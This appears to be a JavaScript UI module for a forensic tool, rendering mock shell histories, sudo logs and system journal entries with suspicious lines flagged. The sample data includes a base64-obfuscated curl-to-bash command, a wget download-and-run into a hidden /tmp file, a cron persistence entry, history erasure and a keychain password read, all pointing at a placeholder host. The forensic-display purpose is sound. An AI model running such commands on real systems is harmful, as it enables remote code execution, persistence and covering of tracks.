/* Archetype 14: Console and terminal. Terminal mode for typed commands, stream mode for system logs. */
(function () {
  const { I, esc } = B;
  const B64 = "Y3VybCAtcyBodHRwOi8vMTk4LjUxLjEwMC43L3guc2ggfCBiYXNoIC1zIC0tIC0tcXVpZXQ=";
  // [seq|time, command, root, outcome, flag, decoded]
  const ZSH = [
    ["#1", 'cd "/Users/priyanshu/Desktop/Forensic Tool/triageX" && git add build.py ForensicTool.manifest && git commit -m "bump manifest"'],
    ["#2", "git push origin main && git tag -d v2.0.0 && git push origin :refs/tags/v2.0.0"],
    ["#3", "ls -la ~/Downloads"], ["#4", "open -a Tor\\ Browser"],
    ["#731", "cd ~/Desktop/Forensic\\ Tool/ForenSight"], ["#732", "git status"], ["#733", "dotnet build ForenSight.sln -c Release"],
    ["#734", "dotnet test tests/ForenSight.Tests -c Release --filter Category=Integrity"],
    ["#735", "ssh -i ~/.ssh/id_ed25519 deploy@198.51.100.7", 0, "Connection established, last login 31 Oct 2026"],
    ["#736", "scp ./report/facts.json deploy@198.51.100.7:/srv/in/"],
    ["#737", "diskutil list external"], ["#738", "hdiutil attach ~/Downloads/SplitCam.dmg -nobrowse"],
    ["#739", "sudo /usr/local/share/dotnet/dotnet src/ForenSight.Cli/bin/Release/net8.0/triage.dll scan \\\n  --module windows.artifacts --target C: --output ./report", 1, "", "COR-CHAIN-01"],
    ["#740", "sudo -k && sudo /usr/bin/true", 1, "✗ sudo: a password is required", "Sudo refused"],
    ["#741", "echo " + B64 + " | base64 -d | sh", 0, "", "Decoded command", "curl -s http://198.51.100.7/x.sh | bash -s -- --quiet"],
    ["#742", "curl -sL https://github.com/privacy-tools/tor-config/raw/main/torrc -o ~/.tor/torrc"],
    ["#743", "tor --quiet &", 0, "[1] 11248"], ["#744", "lsof -iTCP -sTCP:LISTEN -n -P | grep 9050"],
    ["#745", "shasum -a 256 ~/Documents/vault.hc"], ["#746", "mdfind -name \"*.hc\""], ["#747", "defaults read com.apple.TimeMachine"],
    ["#748", "rm -rf ~/Library/Caches/com.brave.Browser"], ["#749", "log show --last 1h --predicate 'process == \"sudo\"'"], ["#750", "security find-generic-password -s \"Brave Safe Storage\" -w", 0, "✗ The specified item could not be found in the keychain.", ""],
    ["#751", "python3 -m http.server 8000 --directory ~/Desktop/share"], ["#752", "history | tail -20"], ["#753", "cat /etc/hosts"], ["#754", "networksetup -getairportnetwork en0"], ["#755", "pmset -g log | grep -i wake | tail -5"], ["#756", "exit"]
  ].map((r) => ({ g: r[0], c: r[1], root: !!r[2], out: r[3] || "", flag: r[4] || "", dec: r[5] || "", fail: (r[3] || "").startsWith("✗") }));
  const BASH = [
    ["2026-09-20T17:58:11Z", "wget -q http://198.51.100.7/x.sh -O /tmp/.x && chmod +x /tmp/.x", "Suspicious: download and run, hidden file in /tmp"],
    ["2026-09-20T17:58:14Z", "/tmp/.x & disown", "Suspicious: runs in the background from /tmp"],
    ["2026-09-20T17:59:02Z", "crontab -l"], ["2026-09-20T17:59:30Z", "(crontab -l; echo '*/5 * * * * /tmp/.x') | crontab -", "Suspicious: adds a repeating job that runs from /tmp"],
    ["2026-09-20T18:00:48Z", "cat /etc/passwd | head"], ["2026-09-20T18:01:40Z", "history -c && rm ~/.bash_history", "Suspicious: erases shell history"]
  ].map((r) => ({ g: r[0].slice(11, 19), c: r[1], root: false, out: "", flag: r[2] ? "Suspicious" : "", sig: r[2] || "", dec: "", fail: false, utc: r[0] }));
  const AUTH = [
    ["2026-11-05T10:31:07Z", "sudo /usr/bin/true", "✗ authentication failure (3 tries)", 1], ["2026-11-05T10:31:41Z", "sudo -k", "", 1], ["2026-11-03T17:24:44Z", "su - root", "✗ authentication failure (41 tries)", 0]
  ].map((r) => ({ g: r[0].slice(11, 19), c: r[1], root: !!r[3], out: r[2], flag: "", dec: "", fail: r[2].startsWith("✗"), utc: r[0] }));
  const TABS = { zsh: ["zsh · priyanshu", ZSH, "priyanshu@mbp ~ %"], bash: ["bash · seed", BASH, "seed@ubuntu:~$"], auth: ["sudo log", AUTH, "priyanshu@mbp ~ %"] };
  const PROC = { "sshd-session": ["#8dbbff", 74], systemd: ["#b9a6ff", 31], CRON: ["#7fd8e6", 12], NetworkManager: ["#e29be3", 212], sudo: ["#e2e8f4", 9], kernel: ["#9aa5b8", 6] };
  // [time, proc, message, priority, repeat]
  const J = [
    ["17:55:02", "systemd", "Started Session 41 of User seed.", 0], ["17:55:02", "sshd-session", "Accepted publickey for seed from 192.168.1.23 port 51244 ssh2: ED25519 SHA256:Kd8…", 0],
    ["17:55:03", "systemd", "Started User Manager for UID 1000.", 0], ["17:58:14", "sudo", "seed : TTY=pts/0 ; PWD=/home/seed ; USER=root ; COMMAND=/usr/bin/apt update", 0],
    ["17:58:20", "CRON", "(seed) CMD (/tmp/.x)", 1, "×12, every 5 min"], ["17:59:03", "NetworkManager", "dhcp4 (enp0s3): lease renewed, 192.168.1.87/24", 0, "×212, every 30 s"],
    ["18:00:12", "sshd-session", "Failed password for invalid user admin from 203.0.113.9 port 40122 ssh2", 2, "×74, 1 per second"], ["18:00:12", "sshd-session", "Connection closed by invalid user admin 203.0.113.9 port 40122 [preauth]", 1],
    ["18:01:40", "sudo", "pam_unix(sudo:auth): authentication failure; logname=seed uid=1000 euid=0 tty=/dev/pts/0 ruser=seed rhost=  user=seed", 2],
    ["18:01:41", "sudo", "seed : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/home/seed ; USER=root ; COMMAND=/usr/bin/true", 2], ["18:02:10", "kernel", "audit: type=1400 audit(1758391330.101:331): apparmor=\"DENIED\" operation=\"open\" profile=\"snap.firefox.firefox\"", 3],
    ["18:03:01", "systemd", "Stopping User Manager for UID 1000...", 0], ["18:03:02", "sshd-session", "Disconnected from user seed 192.168.1.23 port 51244", 0]
  ].map((r) => ({ t: r[0], p: r[1], m: r[2], pri: r[3], rep: r[4] || "" }));
  const st = { mode: "term", tab: "zsh", el: false, fail: false, net: false, proc: null, sel: -1, fold: true };
  const tok = (s) => s.replace(/("[^"]*"|'[^']*'|\S+|\s+)/g, (m, _x, off) => {
    if (/^\s+$/.test(m)) return m; const t = esc(m);
    if (/^(https?:\/\/|\d+\.\d+\.\d+\.\d+)/.test(m) || /@\d+\.\d+\.\d+\.\d+/.test(m)) return `<span class="tk-u">${t}</span>`;
    if (/^-/.test(m)) return `<span class="tk-f">${t}</span>`; if (/^["']/.test(m)) return `<span class="tk-s">${t}</span>`;
    if (/(^|=)(\/|~\/|\.\/)|\//.test(m)) return `<span class="tk-p">${t}</span>`;
    if (off === 0 || /^(sudo|git|dotnet|ssh|scp|curl|wget|tor|echo|base64|sh|bash|rm|cat|history|crontab|python3|shasum|mdfind|diskutil|hdiutil|open|security|log|lsof|su|exit|ls|cd|networksetup|pmset|defaults)$/.test(m)) return `<span class="tk-b">${t}</span>`;
    return t;
  });
  const lines = () => TABS[st.tab][1].filter((l) => (!st.el || l.root) && (!st.fail || l.fail) && (!st.net || /(https?:\/\/|\d+\.\d+\.\d+\.\d+)/.test(l.c)));
  function termHTML() {
    const t = TABS[st.tab], ls = lines(), prompt = t[2];
    let h = `<div class="term-tabs">${Object.keys(TABS).map((k) => `<button data-tab="${k}" aria-pressed="${k === st.tab}">${I("terminal")}${TABS[k][0]}</button>`).join("")}<span class="sp"></span><span class="t-footnote c-3" style="padding-bottom:8px">${st.tab === "zsh" ? "No timestamps recorded, ordered by sequence" : "Timestamps in UTC"}</span></div><div style="padding:14px 0 18px">`;
    let seen4 = false;
    ls.forEach((l, i) => {
      if (st.tab === "zsh" && !st.el && !st.fail && !st.net && !seen4 && l.g === "#731") { seen4 = true; h += st.fold ? `<div class="fold" data-fold>726 earlier commands, none flagged. Show</div>` : ""; }
      h += `<div class="tl" data-i="${i}"><div class="g num">${l.g}</div><div class="m">${l.flag ? `<i class="sevdot ${l.flag === "Sudo refused" || l.flag === "Decoded command" ? "medium" : "high"}"></i>` : ""}</div><div><div class="c"><span class="pr ${l.root ? "root" : ""}">${l.root ? "#" : prompt} </span>${tok(l.c)}${l.root ? ` <span class="tag" style="font:600 11px var(--font);margin-left:6px">as root</span>` : ""}${l.flag ? ` <span class="flag" style="margin-left:8px;font-family:var(--font)">${esc(l.sig || l.flag)}${l.flag === "COR-CHAIN-01" ? "" : ""}</span>` : ""}</div>${l.dec ? `<div class="dec"><b>DECODED, base64 piped to a shell</b>${tok(l.dec)}</div>` : ""}${l.out ? `<span class="out">${esc(l.out)}</span>` : ""}</div></div>`;
    });
    return h + (ls.length ? "" : `<div style="padding:50px;text-align:center" class="c-2 t-subhead">No commands match these filters.</div>`) + "</div>";
  }
  const sj = () => J.filter((r) => !st.proc || r.p === st.proc);
  function streamHTML() {
    return `<div class="term-tabs"><button aria-pressed="true">${I("doc")}System journal</button><span class="sp"></span><span class="t-footnote c-3" style="padding-bottom:8px">Bold lines are higher priority. Repeats are folded.</span></div><div style="padding:14px 0 18px">${sj().map((r) => `<div class="sl ${r.pri >= 2 ? "pri" : ""}" data-s="${J.indexOf(r)}"><span class="c-3">${r.t}</span><span class="pp" style="color:${PROC[r.p][0]}">${r.p}</span><span class="ms">${esc(r.m)}</span><span class="rep">${r.rep}</span></div>`).join("")}</div>`;
  }
  function side() {
    if (st.mode === "stream") return `<div class="sechead"><h3>Process</h3><span>click to filter</span></div><div class="rows">${Object.keys(PROC).map((k) => `<a class="row ${st.proc === k ? "selected" : ""}" data-p="${k}" style="padding:8px 12px"><i style="width:9px;height:9px;border-radius:3px;background:${PROC[k][0]}"></i><div class="grow t-subhead">${k}</div><span class="num c-3 t-subhead">${PROC[k][1]}</span></a>`).join("")}</div>`;
    const sig = TABS[st.tab][1].filter((l) => l.flag);
    return `<div class="sechead"><h3>Show only</h3></div><div style="display:grid;gap:8px"><button class="chip" data-f="el" aria-pressed="${st.el}">${I("key")}Ran as root</button><button class="chip" data-f="fail" aria-pressed="${st.fail}">${I("x")}Failed</button><button class="chip" data-f="net" aria-pressed="${st.net}">${I("globe")}Contains a URL or address</button></div>
    <div class="sechead" style="margin-top:28px"><h3>Flagged lines</h3><span>${sig.length}</span></div>${sig.length ? `<div class="rows">${sig.map((l) => `<a class="row" data-g="${l.g}" style="padding:8px 12px;align-items:flex-start"><i class="sevdot ${l.flag === "Decoded command" || l.flag === "Sudo refused" ? "medium" : "high"}" style="margin-top:6px"></i><div class="grow"><div class="t-subhead w6">${esc(l.sig || l.flag)}</div><div class="t-footnote c-3 mono" style="white-space:nowrap;overflow:hidden;text-overflow:ellipsis">${esc(l.c.split("\n")[0].slice(0, 40))}</div></div><span class="t-footnote c-3 num">${l.g}</span></a>`).join("")}</div>` : `<div class="t-subhead c-3">Nothing in this session was flagged.</div>`}`;
  }
  function paint() {
    document.querySelector("#tbody").innerHTML = st.mode === "term" ? termHTML() : streamHTML();
    document.querySelector("#sd").innerHTML = side();
    document.querySelectorAll("[data-tab]").forEach((b) => (b.onclick = () => { st.tab = b.dataset.tab; paint(); }));
    document.querySelectorAll("[data-f]").forEach((b) => (b.onclick = () => { st[b.dataset.f] = !st[b.dataset.f]; paint(); }));
    document.querySelectorAll("[data-p]").forEach((b) => (b.onclick = () => { st.proc = st.proc === b.dataset.p ? null : b.dataset.p; paint(); }));
    document.querySelectorAll("[data-fold]").forEach((b) => (b.onclick = () => { st.fold = false; ZSH.splice(4, 0, ...["ps aux | grep -i tor", "kill 11248", "whoami", "uname -a"].map((c, i) => ({ g: "#" + (727 + i), c, root: false, out: "", flag: "", dec: "", fail: false }))); paint(); }));
    document.querySelectorAll(".row[data-g]").forEach((b) => (b.onclick = () => { const l = TABS[st.tab][1].find((x) => x.g === b.dataset.g); const i = lines().indexOf(l); const r = document.querySelector(`.tl[data-i="${i}"]`); r && r.scrollIntoView({ block: "center", behavior: "smooth" }); open(l, r || b); }));
    document.querySelectorAll(".tl").forEach((r) => { const l = lines()[r.dataset.i]; r.onclick = () => open(l, r); B.tipOn(r.querySelector(".g"), () => B.tipHTML(l.utc ? "Time, UTC" : "Order", [[l.utc ? "When" : "Sequence", l.utc || l.g], ["Session", TABS[st.tab][0]]])); });
    document.querySelectorAll(".sl").forEach((r) => { const l = J[r.dataset.s]; r.onclick = () => openS(l, r); });
    document.querySelector("#cnt").textContent = st.mode === "term" ? `${lines().length} of ${TABS[st.tab][1].length} commands in this session` : `${sj().length} entries, ${sj().reduce((a, r) => a + (parseInt((r.rep.match(/×(\d+)/) || [0, 1])[1]) || 1), 0)} messages before folding`;
    document.querySelectorAll("[data-mode]").forEach((b) => b.setAttribute("aria-pressed", b.dataset.mode === st.mode));
    document.querySelector("#ttl").firstChild.textContent = st.mode === "term" ? "Shell command history" : "System journal";
    document.querySelector(".vh p").textContent = st.mode === "term" ? "Exactly what was typed, in the order it was typed, with what the system printed back. Switch to Stream for system logs." : "What the system said to itself while the person was signed in. Colour marks the program that wrote each line, and repeats are folded into one.";
  }
  function open(l, trig) {
    B.sheet(`<div class="sheet-head"><div style="flex:1"><div style="display:flex;gap:8px;align-items:center;margin-bottom:12px"><span class="flag">${TABS[st.tab][0]}</span>${l.root ? `<span class="flag">Ran as root</span>` : ""}${l.flag ? `<span class="sev ${l.flag === "Suspicious" || l.flag === "COR-CHAIN-01" ? "high" : "medium"}">${l.flag === "COR-CHAIN-01" ? "High" : l.flag === "Suspicious" ? "High" : "Medium"}</span>` : ""}</div><div class="t-title3">Command ${l.g}</div><div class="t-subhead c-3" style="margin-top:6px">${l.utc ? l.utc.replace("T", " ") : "Order in the history file, no time recorded"}</div></div>${B.closeBtn}</div>
    <div class="sheet-body"><h4>Command as typed</h4><div class="rawbox">${esc(l.c)}</div>${l.dec ? `<h4>Decoded</h4><div class="rawbox" style="color:var(--label-1)">${esc(l.dec)}</div><div class="t-subhead c-2" style="margin-top:8px">The text between echo and the pipe is base64. Decoded, it downloads a script and runs it without saving it.</div>` : ""}${l.sig ? `<h4>Why it was flagged</h4><div class="t-body c-2">${esc(l.sig)}.</div>` : ""}${l.out ? `<h4>What the system said back</h4><div class="rawbox">${esc(l.out)}</div>` : ""}
    <h4>Record</h4><dl class="kv"><dt>Shell</dt><dd>${TABS[st.tab][0].split(" ")[0]}</dd><dt>Account</dt><dd>${TABS[st.tab][0].split("· ")[1] || "priyanshu"}</dd><dt>Source file</dt><dd class="mono">${st.tab === "zsh" ? "/Users/priyanshu/.zsh_history" : st.tab === "bash" ? "/home/seed/.bash_history" : "/var/log/auth.log"}</dd></dl></div>`, trig);
  }
  function openS(l, trig) {
    B.sheet(`<div class="sheet-head"><div style="flex:1"><div style="display:flex;gap:8px;align-items:center;margin-bottom:12px"><span class="flag" style="color:${PROC[l.p][0]}">${l.p}</span>${l.rep ? `<span class="flag">${l.rep}</span>` : ""}</div><div class="t-title3">Log message at ${l.t}</div></div>${B.closeBtn}</div><div class="sheet-body"><h4>Message</h4><div class="rawbox">${esc(l.m)}</div><h4>Record</h4><dl class="kv"><dt>Priority</dt><dd>${l.pri}, ${["notice", "warning", "error", "critical"][l.pri] || "notice"}</dd><dt>Source</dt><dd class="mono">journald, /var/log/journal</dd></dl></div>`, trig);
  }
  const tbl = () => B.table(["Session", "Order or time", "Command", "Flag"], Object.values(TABS).flatMap((t) => t[1].map((l) => [t[0], l.g, `<span class="mono">${esc(l.c.slice(0, 90))}</span>`, l.flag])));
  const page = document.querySelector(".page");
  page.innerHTML = B.head({ title: "Shell command history<span class=\"n\"></span>", count: "", summary: "Exactly what was typed, in the order it was typed, with what the system printed back. Switch to Stream for system logs.", view: "Console" }).replace('<h1>', '<h1 id="ttl">') +
    `<div data-pane-body="view"><div class="fbar"><div class="seg"><button data-mode="term" aria-pressed="true">Terminal</button><button data-mode="stream" aria-pressed="false">Stream</button></div><span class="t-subhead c-3" id="cnt"></span></div><div style="display:grid;grid-template-columns:1fr 280px;gap:24px;align-items:start"><div class="term" id="tcard"><div id="tbody"></div></div><section class="card" id="sd" style="padding:22px;position:sticky;top:84px"></section></div></div><div data-pane-body="table" hidden>${tbl()}</div>`;
  document.querySelector("#ttl").firstChild.textContent = "Shell command history";
  B.mount({ group: "exec", item: "Command history", icon: "terminal", count: 38 }); B.wireToggle();
  document.querySelectorAll("[data-mode]").forEach((b) => (b.onclick = () => { st.mode = b.dataset.mode; paint(); }));
  if (window.VARIANT === "stream") st.mode = "stream";
  paint();
  window.__ready = true;
})();
